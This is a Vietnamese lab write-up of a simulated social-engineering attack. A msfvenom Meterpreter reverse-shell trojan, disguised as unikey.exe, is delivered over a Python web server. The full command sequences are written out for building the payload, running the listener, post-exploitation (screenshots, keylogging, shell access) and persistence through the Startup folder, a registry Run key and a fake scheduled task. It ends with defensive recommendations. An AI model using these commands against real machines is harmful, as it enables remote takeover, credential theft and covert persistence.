# Tấn công Client-Side sử dụng kỹ thuật Social Engineering để phát tán Trojan nhằm chiếm quyền điều khiển (RCE).

Bài thực hành mô phỏng kịch bản tấn công Client-Side Attack kết hợp Social Engineering. Kẻ tấn công đã tạo ra một mã độc (Trojan) ngụy trang dưới dạng file thực thi (unikey.exe), phân phối qua Web Server giả mạo, lừa người dùng tải về và thực thi. Sau khi chiếm được quyền kiểm soát, kẻ tấn công đã thực hiện thu thập thông tin và cài đặt cơ chế duy trì quyền truy cập (Persistence).

## Chi tiết kỹ thuật

Quy trình tấn công được chia làm 5 giai đoạn chính

### Giai đoạn 1: Tạo mã độc (Weaponization)

Kẻ tấn công sử dụng công cụ msfvenom để tạo ra một payload kết nối ngược (Reverse TCP).

- Lệnh thực hiện:
    ```Bash
    msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.182.130 LPORT=4444 -f exe > trojan.exe
    ```
    ![alt text](image.png)
- Phân tích:
    - `-p windows/meterpreter/reverse_tcp`: Chọn payload loại Meterpreter (chạy trên RAM, nhiều tính năng) với cơ chế nạn nhân chủ động kết nối về máy tấn công (bypass firewall chiều inbound).

    - `LHOST/LPORT`: Cấu hình địa chỉ IP và cổng của máy tấn công để mã độc biết nơi kết nối về.

    - `-f exe`: Xuất ra định dạng file thực thi của Windows.

---

### Giai đoạn 2: Phân phối (Delivery)

Kẻ tấn công dựng một Web Server tạm thời để lưu trữ và phát tán file mã độc.

- Lệnh thực hiện:
    ```
    python3 -m http.server 8080
    ```

- Đường dẫn truy cập vào trang web để tải file về (Giả lập phía nạn nhân): `http://192.168.182.130:8080/`

    ![alt text](image-1.png)

- Phân tích: Module `http.server` của Python biến thư mục hiện tại thành một Web Server, cho phép nạn nhân truy cập qua trình duyệt để tải file `unikey.exe`.

---

### Giai đoạn 3: Khai thác & Điều khiển (Exploitation & C2)
Kẻ tấn công thiết lập trình lắng nghe (Listener) trên máy của mình để chờ kết nối từ nạn nhân.

- Lệnh thực hiện:
    ```Bash
    msfconsole
    use exploit/multi/handler
    set payload windows/meterpreter/reverse_tcp
    set LHOST 192.168.182.130
    set LPORT 4444
    exploit
    ```

    ![alt text](image-2.png)

    Chờ đợi nạn nhân click và thực thi file

- Phân tích: Sử dụng module `exploit/multi/handler` đóng vai trò là `C2 Server (Command & Control)`. Các thông số `PAYLOAD`, `LHOST`, `LPORT` phải khớp hoàn toàn với lúc tạo mã độc ở **Giai đoạn 1**. Khi nạn nhân chạy file `unikey.exe`, phiên làm việc (Session) sẽ được thiết lập.

### Giai đoạn 4: Hậu khai thác (Post-Exploitation)
Sau khi có phiên `meterpreter`, kẻ tấn công tiến hành thu thập thông tin nhạy cảm.

![alt text](image-3.png)

- Thu thập thông tin hệ thống:
    - `sysinfo`: Xem tên máy, hệ điều hành (OS), kiến trúc (x64/x86).
-  Giám sát hình ảnh:
    - `screenshot`: Chụp màn hình desktop của nạn nhân để xem họ đang làm gì.
    - `screenshare`: stream trực tiếp màn hình của nạn nhân để xem họ đang làm gì

- Đánh cắp dữ liệu nhập liệu (`Keylogging`):

    - `keyscan_start`: Bắt đầu ghi lại các phím bấm (Sniffing keystrokes).

    - `keyscan_stop`: Dừng ghi (Sau đó thường dùng `keyscan_dump` để xem nội dung như mật khẩu, tin nhắn).

- Truy cập shell của máy nạn nhận bằng lệnh `shell`.

### Giai đoạn 5: Duy trì quyền truy cập (Persistence)

Để đảm bảo vẫn kiểm soát được máy nạn nhân sau khi họ khởi động lại máy, kẻ tấn công cài cắm mã độc vào hệ thống khởi động.

- Lệnh thực hiện (trên CMD của nạn nhân):

    ```DOS
    copy "%USERPROFILE%\Downloads\unikey.exe" "%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup"
    ```

    Lệnh Registry:
    ```
    reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v "UnikeyBackdoor" /t REG_SZ /d "%USERPROFILE%\Downloads\unikey.exe" /f
    ```

    Lệnh Scheduled Task (Cần quyền Admin)
    ```
    schtasks /create /tn "WindowsUpdateFake" /tr "%USERPROFILE%\Downloads\unikey.exe" /sc onlogon /f
    ```

    ![alt text](image-4.png)

- Phân tích:

    - Lợi dụng thư mục **Startup** của Windows. Mọi chương trình nằm trong thư mục này sẽ tự động chạy khi người dùng đăng nhập.

    - Đây là kỹ thuật duy trì quyền truy cập đơn giản nhưng hiệu quả đối với người dùng phổ thông không có thói quen kiểm tra khởi động.


## Biện pháp phòng chống & khắc phục (Recommendations)

Dựa trên các kỹ thuật tấn công đã mô phỏng, dưới đây là các khuyến nghị bảo mật cho hệ thống:

**1. Chống thực thi mã độc (Anti-Malware):**

- Luôn bật và cập nhật Windows Defender hoặc phần mềm diệt virus uy tín. Các payload cơ bản tạo từ msfvenom (như trong bài lab) sẽ bị các phần mềm này phát hiện và xóa ngay lập tức dựa trên chữ ký (signature).

- Không tắt tính năng Real-time Protection.

**2. Giám sát mạng (Network Monitoring):**

- Cấu hình Tường lửa (Firewall) để chặn các kết nối ra ngoài (outbound) đến các cổng lạ (như 4444, 5555...).

- Sử dụng IPS/IDS để phát hiện lưu lượng mạng bất thường (như lưu lượng Meterpreter).

**3. Nâng cao nhận thức người dùng (Security Awareness):**

- Không tải và chạy file .exe từ các đường dẫn lạ hoặc web server không có chứng chỉ bảo mật (HTTP thay vì HTTPS).

- Cẩn trọng với các file ngụy trang (ví dụ file tên unikey.exe nhưng tải từ IP lạ chứ không phải trang chủ unikey.org).

**4. Kiểm tra định kỳ (System Auditing):**
- Thường xuyên kiểm tra thư mục Startup (shell:startup) và Task Manager thẻ Startup để phát hiện các chương trình lạ tự khởi động cùng Windows.